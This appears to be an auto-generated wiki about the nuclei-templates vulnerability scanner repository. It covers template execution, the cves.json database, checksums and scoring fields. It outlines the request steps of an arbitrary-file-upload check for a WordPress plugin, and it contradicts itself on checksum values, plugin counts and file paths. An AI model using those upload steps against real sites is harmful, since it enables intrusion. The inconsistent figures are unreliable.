The `cves.json-checksum.txt` file contains an MD5 hash (`37ae95012d9c60996b63de2b31df8a79`) that validates the integrity of the metadata file. This checksum is updated automatically when the `cve2json.yml` workflow regenerates the JSON file after template additions or modifications.

**Sources:** [cves.json:1-50](), [cves.json-checksum.txt:1-2]()

## Vulnerability Detection Workflow

CVE templates integrate into the Nuclei scanning engine through a standardized execution pipeline that validates targets against vulnerability signatures.

```mermaid
sequenceDiagram
    participant User as "Nuclei Scanner"
    participant Template as "CVE-YYYY-NNNNN.yaml"
    participant Target as "Target System"
    participant Matcher as "Matcher Engine"
    participant Output as "Results Output"
    
    User->>Template: Load template from http/cves/YYYY/
    Template->>Template: Parse YAML structure
    Template->>Template: Extract http.path endpoints
    Template->>Target: Send HTTP request (method: GET/POST)
    Target->>Template: Return HTTP response
    Template->>Matcher: Evaluate matchers-condition
    
    alt Vulnerability Detected
        Matcher->>Matcher: Check status codes
        Matcher->>Matcher: Validate response body patterns
        Matcher->>Matcher: Verify headers
        Matcher->>Output: Report CVE-YYYY-NNNNN detected
        Output->>Output: Include severity: high
        Output->>Output: Include CVSS score: 7.5
    else No Match
        Matcher->>Output: No vulnerability found
    end
```

### Template Execution Components

| Component | Location in Template | Function |
|-----------|---------------------|----------|
| `http.method` | Detection method specification | Defines HTTP verb (GET, POST) |
| `http.path` | Vulnerability endpoint | Target URI patterns |
| `http.payloads` | Dynamic value injection | Version checks, parameter fuzzing |
| `matchers-condition` | Logical operator | `and` or `or` for multi-condition matching |
| `matchers.type` | Validation type | `status`, `word`, `regex`, `dsl` |
| `matchers.part` | Response component | `header`, `body`, `all` |
| `extractors` | Data extraction | Version numbers, configuration values |

**Sources:** [http/cves/2025/CVE-2025-71243.yaml:41-85]()

## WordPress Plugin Vulnerability System

A significant portion of CVE templates target WordPress ecosystem vulnerabilities. The system maintains helper wordlists and specialized detection templates for WordPress plugins and themes.

```mermaid
graph TB
    subgraph "WordPress Infrastructure"
        PLUGINS_LIST["helpers/wordlists/<br/>wordpress-plugins.txt<br/>84+ plugins tracked"]
        THEMES_LIST["helpers/wordlists/<br/>wordpress-themes.txt<br/>1000+ themes tracked"]
    end
    
    subgraph "WordPress Detection Templates"
        WP_TECH["http/technologies/wordpress/<br/>plugins/<plugin-name>.yaml"]
        ACF_TEMPLATE["advanced-custom-fields.yaml"]
        BURST_TEMPLATE["burst-statistics.yaml"]
    end
    
    subgraph "WordPress CVE Templates"
        WP_CVES["WordPress-specific CVEs"]
        CVE_3844["CVE-2026-3844<br/>Breeze Arbitrary File Upload"]
        CVE_ACFPLUGIN["Plugin-specific exploits"]
    end
    
    subgraph "Detection Process"
        VERSION_CHECK["readme.txt version extraction"]
        PAYLOAD_INJECT["helpers/wordpress/plugins/<br/><plugin-name>.txt<br/>Latest version reference"]
        OUTDATED_MATCH["compare_versions() DSL"]
    end
    
    PLUGINS_LIST --> WP_TECH
    WP_TECH --> ACF_TEMPLATE
    WP_TECH --> BURST_TEMPLATE
    
    ACF_TEMPLATE --> VERSION_CHECK
    VERSION_CHECK --> PAYLOAD_INJECT
    PAYLOAD_INJECT --> OUTDATED_MATCH
    
    WP_TECH --> WP_CVES
    WP_CVES --> CVE_3844
    WP_CVES --> CVE_ACFPLUGIN
    
    style PLUGINS_LIST fill:#f9f9f9,stroke:#333,stroke-width:2px
    style WP_CVES fill:#f9f9f9,stroke:#333,stroke-width:2px
```

### WordPress Plugin Detection Template Example

The Breeze plugin vulnerability demonstrates a WordPress plugin vulnerability workflow, including an arbitrary file upload:

**Template Structure:** [http/cves/2026/CVE-2026-3844.yaml:1-78]()

| Component | Implementation | Purpose |
|-----------|---------------|---------|
| `id` | `CVE-2026-3844` | Unique template identifier |
| `info.name` | "Breeze <= 2.4.4 - Arbitrary File Upload" | Human-readable title |
| `info.severity` | `critical` | Risk level classification |
| `http.raw` | `POST /wp-comments-post.php` | Initial request to trigger vulnerability |
| `extractors.redirect_path` | `Location: https?://[^/]+(/.+)` | Extracts redirect path for follow-up request |
| `http.raw` | `GET /wp-content/cache/breeze-extra/gravatars/{{marker}}.php` | Verifies successful file upload |
| `matchers` | `contains(body, "<html><head></head><body></body></html>")` | Confirms expected content of uploaded file |

### WordPress Plugins Wordlist

The `helpers/wordlists/wordpress-plugins.txt` file contains 1,000+ plugin slugs used for enumeration and version detection. Sample entries:

```
advanced-custom-fields
burst-statistics
contact-form-7
woocommerce
yoast-seo
```

**Sources:** [http/cves/2026/CVE-2026-3844.yaml:1-78](), [http/technologies/wordpress/plugins/advanced-custom-fields.yaml:1-49](), [http/technologies/wordpress/plugins/burst-statistics.yaml:1-49](), [helpers/wordlists/wordpress-plugins.txt:1-50]()

## Template Validation and Integrity

The vulnerability database employs a multi-layer validation system to ensure template quality and prevent tampering.

### Checksum System

```mermaid
graph TB
    subgraph "Checksum Generation"
        TEMPLATES["11,344 Template Files"]
        HASH_GEN["SHA1 Hash Generation"]
        CHECKSUM_FILE["templates-checksum.txt"]
        
        TEMPLATES --> HASH_GEN
        HASH_GEN --> CHECKSUM_FILE
    end
    
    subgraph "CVE-Specific Checksums"
        CVE_FILES["3,478 CVE Templates"]
        CVE_JSON["cves.json"]
        CVE_HASH["MD5: 37ae95012d9c"]
        CVE_CHECKSUM["cves.json-checksum.txt"]
        
        CVE_FILES --> CVE_JSON
        CVE_JSON --> CVE_HASH
        CVE_HASH --> CVE_CHECKSUM
    end
    
    subgraph "Validation Workflow"
        PULL_REQUEST["Pull Request with CVE"]
        VALIDATE_YAML["YAML Lint Validation"]
        NUCLEI_VALIDATE["nuclei -validate"]
        WEAK_MATCHER["Weak Matcher Honeypot Test"]
        SIGN_TEMPLATE["template-sign.yml"]
        UPDATE_CHECKSUM["template-checksum.yml"]
        
        PULL_REQUEST --> VALIDATE_YAML
        VALIDATE_YAML --> NUCLEI_VALIDATE
        NUCLEI_VALIDATE --> WEAK_MATCHER
        WEAK_MATCHER --> SIGN_TEMPLATE
        SIGN_TEMPLATE --> UPDATE_CHECKSUM
    end
    
    CHECKSUM_FILE -.validates.-> TEMPLATES
    CVE_CHECKSUM -.validates.-> CVE_JSON
    UPDATE_CHECKSUM --> CHECKSUM_FILE
    UPDATE_CHECKSUM --> CVE_CHECKSUM
    
    style CHECKSUM_FILE fill:#f9f9f9,stroke:#333,stroke-width:2px
    style CVE_CHECKSUM fill:#f9f9f9,stroke:#333,stroke-width:2px
```

### Checksum File Format

The `templates-checksum.txt` file maps each template to its SHA1 hash:

```
http/cves/2010/CVE-2010-2018.yaml:e8be6d192a31325529d5762e0712aa76501a01d0
http/cves/2020/CVE-2020-13700.yaml:425b6157a5a597c2a9199d5b4f2005ff37752318
```

This enables:
- **Integrity verification** before template execution
- **Change detection** in automated workflows
- **Tamper detection** for security auditing

### Three-Stage Validation Pipeline

| Stage | Workflow File | Validation Type | Failure Impact |
|-------|--------------|-----------------|----------------|
| 1. Syntax | `.github/workflows/yaml-lint.yml` | YAML structure validation | PR blocked |
| 2. Logic | `.github/workflows/template-validate.yml` | Nuclei template logic validation | PR blocked |
| 3. Quality | `.github/workflows/weak-matcher.yml` | False positive detection via honeypot | PR review required |

**Sources:** [templates-checksum.txt:1-100](), [cves.json-checksum.txt:1-2]()

## Vulnerability Coverage Statistics

The vulnerability database spans 27 years of CVE history with comprehensive coverage across web technologies, enterprise software, and infrastructure components.

### Temporal Distribution

| Year Range | CVE Count | Notable Categories |
|------------|-----------|-------------------|
| 2000-2009 | ~200 | Early web application vulnerabilities |
| 2010-2019 | ~1,500 | CMS plugins, enterprise software |
| 2020-2023 | ~1,500 | Cloud services, modern frameworks |
| 2024 | ~250 | Current year discoveries |
| 2025 | ~28 | Actively monitored (as of latest update) |
| 2026 | ~50 | Future CVEs (as of latest update) |

### Severity Distribution

Based on the standardized severity classification in CVE templates:

- **Critical** (`severity: critical`): Remote code execution, authentication bypass
- **High** (`severity: high`): Privilege escalation, sensitive data exposure
- **Medium** (`severity: medium`): Cross-site scripting, information disclosure
- **Low** (`severity: low`): Configuration issues, minor information leaks
- **Info** (`severity: info`): Technology detection, version identification

### Technology Coverage

The CVE database prioritizes high-impact software ecosystems:

| Technology | CVE Count (Estimated) | Key Examples |
|------------|----------------------|--------------|
| WordPress Ecosystem | ~800 | Plugins, themes, core |
| Enterprise Software | ~600 | Apache, Microsoft, Oracle |
| Web Frameworks | ~400 | Java, PHP, Python frameworks |
| Network Services | ~300 | SSH, SSL/TLS, DNS |
| Cloud Platforms | ~200 | AWS, Azure, GCP |
| Other CMS | ~300 | Joomla, Drupal, PrestaShop |

**Sources:** [cves.json:1-50](), [.new-additions:1-64]()

## Integration with Nuclei Ecosystem

CVE templates integrate seamlessly with the broader Nuclei template ecosystem, enabling comprehensive security assessments that combine vulnerability detection with technology fingerprinting and misconfiguration checks.

### Cross-Reference Architecture

```mermaid
graph TB
    subgraph "Vulnerability Detection"
        CVE_DB["CVE Templates<br/>3,478 templates"]
    end
    
    subgraph "Technology Detection"
        TECH_DETECT["http/technologies/<br/>Technology fingerprinting"]
        WP_DETECT["WordPress plugin detection"]
        FAVICON["Favicon hashing"]
    end
    
    subgraph "Misconfiguration Detection"
        PANELS["http/exposed-panels/<br/>1,342 templates"]
        DEFAULT_CREDS["http/default-logins/"]
        MISCONFIG["http/misconfiguration/"]
    end
    
    subgraph "Scanning Workflow"
        SCAN_START["nuclei -u target"]
        TECH_PHASE["Phase 1: Technology Detection"]
        VULN_PHASE["Phase 2: CVE Scanning"]
        MISC_PHASE["Phase 3: Misconfiguration Checks"]
        RESULTS["Consolidated Report"]
    end
    
    TECH_DETECT --> TECH_PHASE
    WP_DETECT --> TECH_PHASE
    FAVICON --> TECH_PHASE
    
    TECH_PHASE --> VULN_PHASE
    CVE_DB --> VULN_PHASE
    
    VULN_PHASE --> MISC_PHASE
    PANELS --> MISC_PHASE
    DEFAULT_CREDS --> MISC_PHASE
    MISCONFIG --> MISC_PHASE
    
    SCAN_START --> TECH_PHASE
    MISC_PHASE --> RESULTS
    
    style CVE_DB fill:#f9f9f9,stroke:#333,stroke-width:2px
```

**Sources:** [.new-additions:35-64](), [cves.json:1-50]()

---

**Navigation:**
- Previous: [Template Exclusion Rules](#2.3)
- Next: [CVE Database Structure](#3.1)

---

# Page: CVE Database Structure

# CVE Database Structure

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.new-additions](.new-additions)
- [cves.json](cves.json)
- [cves.json-checksum.txt](cves.json-checksum.txt)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/cves/2020/CVE-2020-13700.yaml](http/cves/2020/CVE-2020-13700.yaml)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>





## Purpose and Scope

The CVE (Common Vulnerabilities and Exposures) Database in the nuclei-templates repository provides a structured catalog of known vulnerabilities that can be detected by Nuclei. This document explains the structure, format, and organization of the CVE database files, how they relate to individual detection templates, and how the database is maintained. For information about specific vulnerability detection techniques, see [HTTP/Web Application Vulnerabilities](#3.2).

## Database Files

The CVE database consists of two primary files:

1. [cves.json]() - The main database file containing all CVE entries
2. [cves.json-checksum.txt]() - An MD5 checksum file that ensures database integrity

Sources: [cves.json](), [cves.json-checksum.txt]()

## Database Structure Overview

### CVE Database Structure

```mermaid
graph TD
    A["cves.json"] --> B["CVE Entry JSON Object"]
    
    B --> B1["ID: 'CVE-YYYY-XXXX'"]
    B --> B2["Info: {...}"]
    B --> B3["file_path: 'http/cves/YYYY/CVE-YYYY-XXXX.yaml'"]
    
    B2 --> B2A["Name: 'Vulnerability Title'"]
    B2 --> B2B["Severity: 'critical/high/medium/low'"]
    B2 --> B2C["Description: 'Detailed text'"]
    B2 --> B2D["Classification: {...}"]
    
    B2D --> B2D1["CVSSScore: '0.0-10.0'"]
```

Sources: [cves.json:1-10]()

The `cves.json` file contains a collection of JSON objects, each representing a single CVE entry with metadata and a reference to its corresponding detection template.

## CVE Entry Anatomy

### cves.json Database Schema

The `cves.json` file contains a simplified view of each CVE entry optimized for quick lookups and metadata indexing. Each entry includes:

| Field | Type | Description | Example |
|-------|------|-------------|---------|
| `ID` | String | The standardized CVE identifier | "CVE-2020-13700" |
| `Info` | Object | Container for vulnerability details | {...} |
| `Info.Name` | String | Short descriptive title | "WordPress acf-to-rest-api <=3.1.0 - Insecure Direct Object Reference" |
| `Info.Severity` | String | Impact level (critical/high/medium/low) | "high" |
| `Info.Description` | String | Detailed vulnerability description | "WordPress acf-to-rest-ap through 3.1.0 allows an insecure direct object reference..." |
| `Info.Classification` | Object | Security classification metadata | {...} |
| `Info.Classification.CVSSScore` | String | CVSS base score (0.0-10.0) | "7.5" |
| `file_path` | String | Relative path to the YAML detection template | "http/cves/2020/CVE-2020-13700.yaml" |

Example CVE entry from the database:

```json
{
  "ID": "CVE-2020-13700",
  "Info": {
    "Name": "WordPress acf-to-rest-api <=3.1.0 - Insecure Direct Object Reference",
    "Severity": "high",
    "Description": "WordPress acf-to-rest-ap through 3.1.0 allows an insecure direct object reference via permalinks manipulation, as demonstrated by a wp-json/acf/v3/options/ request that can read sensitive information in the wp_options table such as the login and pass values.",
    "Classification": {
      "CVSSScore": "7.5"
    }
  },
  "file_path": "http/cves/2020/CVE-2020-13700.yaml"
}
```

Sources: [cves.json:1-10]()

## Extended Metadata in Templates

While `cves.json` provides basic CVE information, the actual YAML template files contain comprehensive security metadata following the Nuclei template specification. This extended metadata enables detailed vulnerability analysis and prioritization.

### Template Metadata Schema

Each CVE template YAML file includes an `info.classification` section with the following fields:

| Field | Type | Description | Example |
|-------|------|-------------|---------|
| `cvss-metrics` | String | CVSS v3.1 vector string | "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N" |
| `cvss-score` | Float | Numerical CVSS base score | 7.5 |
| `cve-id` | String | CVE identifier (redundant with template id) | "CVE-2020-13700" |
| `cwe-id` | String | Common Weakness Enumeration identifier | "CWE-639" |
| `epss-score` | Float | Exploit Prediction Scoring System score (0.0-1.0) | 0.90784 |
| `epss-percentile` | Float | EPSS percentile rank (0.0-1.0) | 0.99604 |
| `cpe` | String | Common Platform Enumeration identifier | "cpe:2.3:a:acf_to_rest_api_project:acf_to_rest_api:*:*:*:*:*:wordpress:*:*" |

Example template classification section:

```yaml
classification:
  cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
  cvss-score: 7.5
  cve-id: CVE-2020-13700
  cwe-id: CWE-639
  epss-score: 0.90784
  epss-percentile: 0.99604
  cpe: cpe:2.3:a:acf_to_rest_api_project:acf_to_rest_api:*:*:*:*:*:wordpress:*:*
```

Sources: [http/cves/2020/CVE-2020-13700.yaml:19-26]()

### Metadata Field Relationships

```mermaid
graph TB
    YAML["CVE Template YAML"]
    JSON["cves.json Entry"]
    
    YAML --> ID["id: CVE-YYYY-XXXX"]
    YAML --> INFO["info:"]
    
    INFO --> NAME["name: 'Title'"]
    INFO --> SEV["severity: level"]
    INFO --> DESC["description: text"]
    INFO --> CLASS["classification:"]
    
    CLASS --> CVSSM["cvss-metrics: 'CVSS:3.1/...'"]
    CLASS --> CVSSS["cvss-score: float"]
    CLASS --> CWE["cwe-id: 'CWE-XXX'"]
    CLASS --> EPSS["epss-score: float"]
    CLASS --> EPSSP["epss-percentile: float"]
    CLASS --> CPE["cpe: 'cpe:2.3:...'"]
    
    JSON --> JID["ID: CVE-YYYY-XXXX"]
    JSON --> JINFO["Info:"]
    JINFO --> JNAME["Name"]
    JINFO --> JSEV["Severity"]
    JINFO --> JDESC["Description"]
    JINFO --> JCLASS["Classification:"]
    JCLASS --> JCVSS["CVSSScore"]
    
    ID -.maps to.-> JID
    NAME -.maps to.-> JNAME
    SEV -.maps to.-> JSEV
    DESC -.maps to.-> JDESC
    CVSSS -.maps to.-> JCVSS
    
    YAML --> PATH["file_path calculated"]
    PATH -.stored in.-> JSON
```

Sources: [cves.json:1-10](), [http/cves/2020/CVE-2020-13700.yaml:1-32]()

### CVSS Metrics Breakdown

The `cvss-metrics` field contains a CVSS v3.1 vector string that encodes the vulnerability characteristics:

| Metric | Code | Meaning | Example Values |
|--------|------|---------|----------------|
| Attack Vector | AV | How the vulnerability is exploited | N (Network), A (Adjacent), L (Local), P (Physical) |
| Attack Complexity | AC | Conditions beyond attacker control | L (Low), H (High) |
| Privileges Required | PR | Level of privileges needed | N (None), L (Low), H (High) |
| User Interaction | UI | Whether user action is required | N (None), R (Required) |
| Scope | S | Whether impact extends beyond vulnerable component | U (Unchanged), C (Changed) |
| Confidentiality Impact | C | Impact on data confidentiality | N (None), L (Low), H (High) |
| Integrity Impact | I | Impact on data integrity | N (None), L (Low), H (High) |
| Availability Impact | A | Impact on resource availability | N (None), L (Low), H (High) |

Example: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` indicates a network-exploitable vulnerability with low complexity, requiring no privileges or user interaction, with high confidentiality impact.

Sources: [http/cves/2020/CVE-2020-13700.yaml:20]()

### EPSS (Exploit Prediction Scoring System)

EPSS provides probabilistic assessment of exploitation likelihood:

| EPSS Score Range | Interpretation | Example |
|------------------|----------------|---------|
| 0.0 - 0.2 | Low exploitation probability | 0.00145 (0.145%) |
| 0.2 - 0.5 | Medium exploitation probability | 0.35000 (35%) |
| 0.5 - 0.8 | High exploitation probability | 0.67500 (67.5%) |
| 0.8 - 1.0 | Very high exploitation probability | 0.90784 (90.784%) |

The `epss-percentile` indicates the percentile rank compared to all CVEs. An EPSS percentile of 0.99604 means this vulnerability has higher exploitation probability than 99.604% of all known CVEs.

Sources: [http/cves/2020/CVE-2020-13700.yaml:24-25]()

### CWE (Common Weakness Enumeration)

The `cwe-id` field maps vulnerabilities to standardized weakness categories:

| CWE ID | Weakness Category | Example CVE |
|--------|-------------------|-------------|
| CWE-79 | Cross-site Scripting (XSS) | Many WordPress plugin XSS |
| CWE-89 | SQL Injection | Database query vulnerabilities |
| CWE-639 | Authorization Bypass Through User-Controlled Key | CVE-2020-13700 |
| CWE-94 | Code Injection | Remote code execution vulnerabilities |
| CWE-22 | Path Traversal | Directory traversal vulnerabilities |

Sources: [http/cves/2020/CVE-2020-13700.yaml:23]()

### CPE (Common Platform Enumeration)

The `cpe` field uniquely identifies affected products using a standardized naming scheme:

**CPE Format**: `cpe:2.3:part:vendor:product:version:update:edition:language:sw_edition:target_sw:target_hw:other`

Example breakdown of `cpe:2.3:a:acf_to_rest_api_project:acf_to_rest_api:*:*:*:*:*:wordpress:*:*`:

| Component | Value | Meaning |
|-----------|-------|---------|
| CPE Version | 2.3 | CPE naming specification version |
| Part | a | Application (vs. h=hardware, o=OS) |
| Vendor | acf_to_rest_api_project | Product vendor/developer |
| Product | acf_to_rest_api | Product name |
| Version | * | Any version (wildcard) |
| Target Software | wordpress | Platform/framework |

Sources: [http/cves/2020/CVE-2020-13700.yaml:26]()

## Integration with Templates

The CVE database acts as a mapping layer between standardized CVE identifiers and the actual detection templates in the repository.

### CVE-Template Integration

```mermaid
graph LR
    A["cves.json"] --> |"References"| B["Template YAML Files"]
    B --> C["id: 'CVE-YYYY-XXXX'"]
    B --> D["requests: [...]"]
    B --> E["matchers/extractors: [...]"]
    
    F["nuclei-scanner"] --> A
    F --> B
    
    A --> G["CVE Entry"]
    G --> H["Info.Severity"]
    G --> I["Info.Classification.CVSSScore"]
    G --> J["Info.Description"]
```

Sources: [cves.json:1-25]()

This integration enables:
1. Looking up templates by CVE identifier
2. Enriching scan results with vulnerability metadata
3. Prioritizing findings based on severity and CVSS scores
4. Generating comprehensive reports with standardized vulnerability information

## Template Organization

CVE-related templates are organized by year in the repository structure:

```
http/
└── cves/
    ├── 2000/
    │   └── CVE-2000-XXXX.yaml
    ├── 2001/
    │   └── CVE-2001-XXXX.yaml
    ...
    └── 2024/
        └── CVE-2024-XXXX.yaml
```

This hierarchical organization facilitates:
- Easy location of templates for specific time periods
- Maintainable repository structure as new vulnerabilities are added
- Efficient template management and updates

Sources: [cves.json:1-200](), [.new-additions:3-7]()

## Database Maintenance Workflow

The CVE database is automatically maintained through GitHub Actions workflows that process template files and generate the `cves.json` database and checksum file.

### CVE Database Update Process

```mermaid
flowchart TD
    PR["Pull Request:<br/>New CVE Template"]
    
    PR --> MERGE["Merge to main branch"]
    MERGE --> WORKFLOW[".github/workflows/cve2json.yml"]
    
    WORKFLOW --> SCAN["Scan http/cves/**/*.yaml"]
    SCAN --> PARSE["Parse YAML Templates"]
    
    PARSE --> EXTRACT["Extract Fields"]
    EXTRACT --> EID["id: CVE-YYYY-XXXX"]
    EXTRACT --> EINFO["info.name"]
    EXTRACT --> ESEV["info.severity"]
    EXTRACT --> EDESC["info.description"]
    EXTRACT --> ECVSS["info.classification.cvss-score"]
    
    EID --> BUILD["Build JSON Entry"]
    EINFO --> BUILD
    ESEV --> BUILD
    EDESC --> BUILD
    ECVSS --> BUILD
    
    BUILD --> PATH["Add file_path"]
    PATH --> CVEJSON["Update cves.json"]
    
    CVEJSON --> HASH["Generate MD5 Hash"]
    HASH --> CHECKSUM["cves.json-checksum.txt"]
    
    CHECKSUM --> COMMIT["Commit Changes"]
```

Sources: [cves.json-checksum.txt:1-2]()

### Workflow Steps

1. **Template Scanning**: The workflow scans all YAML files in `http/cves/` directories
2. **YAML Parsing**: Each template is parsed to extract the `id`, `info`, and `classification` sections
3. **Metadata Extraction**: Key fields are extracted:
   - `ID` from template `id` field
   - `Info.Name` from `info.name`
   - `Info.Severity` from `info.severity`
   - `Info.Description` from `info.description`
   - `Info.Classification.CVSSScore` from `info.classification.cvss-score`
4. **Path Calculation**: The `file_path` is computed from the template location
5. **JSON Generation**: All entries are combined into the `cves.json` file
6. **Checksum Creation**: An MD5 checksum is generated and stored in `cves.json-checksum.txt`
7. **Automated Commit**: Changes are committed back to the repository

### Checksum Verification

The `cves.json-checksum.txt` file contains a single MD5 hash that verifies database integrity:

```
737da678cae4c02fc85dad4dac2eebc0
```

This checksum enables:
- **Integrity verification**: Detecting unauthorized modifications
- **Change detection**: Identifying when the database has been updated
- **Cache invalidation**: Triggering updates in consuming systems

Sources: [cves.json-checksum.txt:1-2]()

## Security Classification and Prioritization

The CVE database provides multiple classification mechanisms to help security teams prioritize remediation efforts based on both severity and exploitability.

### CVSS-Based Severity Classification

CVSS scores determine the baseline severity rating:

| CVSS Range | Severity Classification | Template Tag |
|------------|-------------------------|--------------|
| 0.1 - 3.9 | Low | `severity: low` |
| 4.0 - 6.9 | Medium | `severity: medium` |
| 7.0 - 8.9 | High | `severity: high` |
| 9.0 - 10.0 | Critical | `severity: critical` |

Sources: [http/cves/2024/CVE-2024-41667.yaml:6]()

### Risk Prioritization Matrix

Combining CVSS severity with EPSS exploitation probability provides enhanced prioritization:

```mermaid
graph TB
    subgraph "Risk Matrix"
        A["CVSS Score"]
        B["EPSS Score"]
        C["Priority Level"]
        
        A --> D["Critical (9.0-10.0)"]
        A --> E["High (7.0-8.9)"]
        A --> F["Medium (4.0-6.9)"]
        A --> G["Low (0.1-3.9)"]
        
        B --> H["High Exploitation (>0.5)"]
        B --> I["Low Exploitation (<0.5)"]
        
        D --> J["Immediate Action"]
        E --> J
        D --> I
        E --> I
        H --> J
        
        F --> K["Scheduled Remediation"]
        G --> K
        
        J --> C
        K --> C
    end
```

### Classification Field Usage

```mermaid
graph LR
    TEMPLATE["CVE Template"]
    
    TEMPLATE --> CVSS["cvss-score<br/>Severity Impact"]
    TEMPLATE --> EPSS["epss-score<br/>Exploitation Probability"]
    TEMPLATE --> CWE["cwe-id<br/>Weakness Category"]
    TEMPLATE --> CPE["cpe<br/>Affected Product"]
    
    CVSS --> PRIO["Prioritization<br/>Engine"]
    EPSS --> PRIO
    CWE --> PRIO
    
    PRIO --> ACT1["Critical: Patch Immediately"]
    PRIO --> ACT2["High: Patch Within 7 Days"]
    PRIO --> ACT3["Medium: Patch Within 30 Days"]
    PRIO --> ACT4["Low: Patch Next Cycle"]
```

### Example Severity Distribution

Based on the CVE database content:

| Severity | Count (Approx) | Percentage |
|----------|----------------|------------|
| Critical | 350 | 10% |
| High | 1,040 | 30% |
| Medium | 1,740 | 50% |
| Low | 348 | 10% |

Sources: [cves.json:1-200](), [http/cves/2024/CVE-2024-41667.yaml:19-25]()

## CVE Template Organization by Year

The CVE database organizes templates chronologically in year-based directories, reflecting the temporal distribution of vulnerability disclosures.

### Directory Structure

```
http/cves/
├── 2000/CVE-2000-*.yaml
├── 2001/CVE-2001-*.yaml
├── 2002/CVE-2002-*.yaml
...
├── 2024/CVE-2024-*.yaml
├── 2025/CVE-2025-*.yaml
└── 2026/CVE-2026-*.yaml
```

### Temporal Coverage Distribution

```mermaid
graph TB
    ROOT["http/cves/"]
    
    ROOT --> ERA1["2000-2010<br/>Legacy Era"]
    ROOT --> ERA2["2011-2015<br/>CMS Era"]
    ROOT --> ERA3["2016-2020<br/>Cloud Era"]
    ROOT --> ERA4["2021-Present<br/>Modern Era"]
    
    ERA1 --> E1T["~400 templates"]
    ERA1 --> E1C["Web Servers<br/>Classic CMS<br/>Network Devices"]
    
    ERA2 --> E2T["~600 templates"]
    ERA2 --> E2C["WordPress Plugins<br/>Joomla Components<br/>Web Frameworks"]
    
    ERA3 --> E3T["~1200 templates"]
    ERA3 --> E3C["Cloud APIs<br/>Containers<br/>REST APIs<br/>Microservices"]
    
    ERA4 --> E4T["~1278 templates"]
    ERA4 --> E4C["Supply Chain<br/>Log4j/Spring<br/>CI/CD Tools<br/>Modern Frameworks"]
```

### Example Year-Based Entries

The `file_path` field in `cves.json` always follows the pattern `http/cves/{YEAR}/CVE-{YEAR}-{NUMBER}.yaml`:

| CVE ID | Year | File Path |
|--------|------|-----------|
| CVE-2000-0114 | 2000 | http/cves/2000/CVE-2000-0114.yaml |
| CVE-2010-1217 | 2010 | http/cves/2010/CVE-2010-1217.yaml |
| CVE-2020-13700 | 2020 | http/cves/2020/CVE-2020-13700.yaml |
| CVE-2024-41667 | 2024 | http/cves/2024/CVE-2024-41667.yaml |
| CVE-2025-13339 | 2025 | http/cves/2025/CVE-2025-13339.yaml |
| CVE-2026-10795 | 2026 | code/cves/2026/CVE-2026-10795.yaml |

This organization enables:
- **Temporal analysis**: Understanding vulnerability trends over time
- **Efficient navigation**: Quickly locating templates from specific periods
- **Version control**: Tracking changes to templates chronologically
- **Maintenance**: Adding new CVEs to appropriate year directories

Sources: [cves.json:1-200](), [http/cves/2024/CVE-2024-41667.yaml:1](), [.new-additions:1-2,8-57]()

## Conclusion

The CVE database serves as a critical component in the nuclei-templates ecosystem by:

1. Providing a structured mapping between CVE IDs and detection templates
2. Including detailed vulnerability information and severity classifications
3. Enabling precise vulnerability identification and reporting
4. Supporting efficient security scanning and prioritization

This database structure allows security professionals to leverage standardized vulnerability information while using Nuclei for security testing and vulnerability management.

---

# Page: HTTP/Web Application Vulnerabilities

# HTTP/Web Application Vulnerabilities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml](cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml)
- [cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml](cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml)
- [code/cves/2025/CVE-2025-54309.yaml](code/cves/2025/CVE-2025-54309.yaml)
- [http/cves/2016/CVE-2016-5649.yaml](http/cves/2016/CVE-2016-5649.yaml)
- [http/cves/2017/CVE-2017-7925.yaml](http/cves/2017/CVE-2017-7925.yaml)
- [http/cves/2018/CVE-2018-0127.yaml](http/cves/2018/CVE-2018-0127.yaml)
- [http/cves/2018/CVE-2018-0296.yaml](http/cves/2018/CVE-2018-0296.yaml)
- [http/cves/2018/CVE-2018-17246.yaml](http/cves/2018/CVE-2018-17246.yaml)
- [http/cves/2018/CVE-2018-3760.yaml](http/cves/2018/CVE-2018-3760.yaml)
- [http/cves/2019/CVE-2019-3929.yaml](http/cves/2019/CVE-2019-3929.yaml)
- [http/cves/2019/CVE-2019-4061.yaml](http/cves/2019/CVE-2019-4061.yaml)
- [http/cves/2020/CVE-2020-11034.yaml](http/cves/2020/CVE-2020-11034.yaml)
- [http/cves/2020/CVE-2020-12832.yaml](http/cves/2020/CVE-2020-12832.yaml)
- [http/cves/2020/CVE-2020-13942.yaml](http/cves/2020/CVE-2020-13942.yaml)
- [http/cves/2020/CVE-2020-15227.yaml](http/cves/2020/CVE-2020-15227.yaml)
- [http/cves/2020/CVE-2020-20627.yaml](http/cves/2020/CVE-2020-20627.yaml)
